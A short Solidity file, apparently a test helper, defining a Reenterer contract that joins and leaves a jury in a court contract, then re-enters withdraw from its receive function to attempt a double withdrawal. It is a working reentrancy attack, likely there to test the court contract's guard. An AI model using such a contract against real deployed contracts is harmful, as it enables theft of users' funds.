// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface ICourtR {
    function joinJury() external payable;
    function leaveJury() external;
    function withdraw() external;
}

/// @notice Атакувальник, що намагається повторно викликати withdraw з receive.
contract Reenterer {
    ICourtR public court;
    uint256 public reentries;

    function attack(ICourtR c) external payable {
        court = c;
        c.joinJury{value: msg.value}();
        c.leaveJury();
        c.withdraw();
    }

    receive() external payable {
        if (reentries == 0) {
            reentries = 1;
            court.withdraw();
        }
    }
}
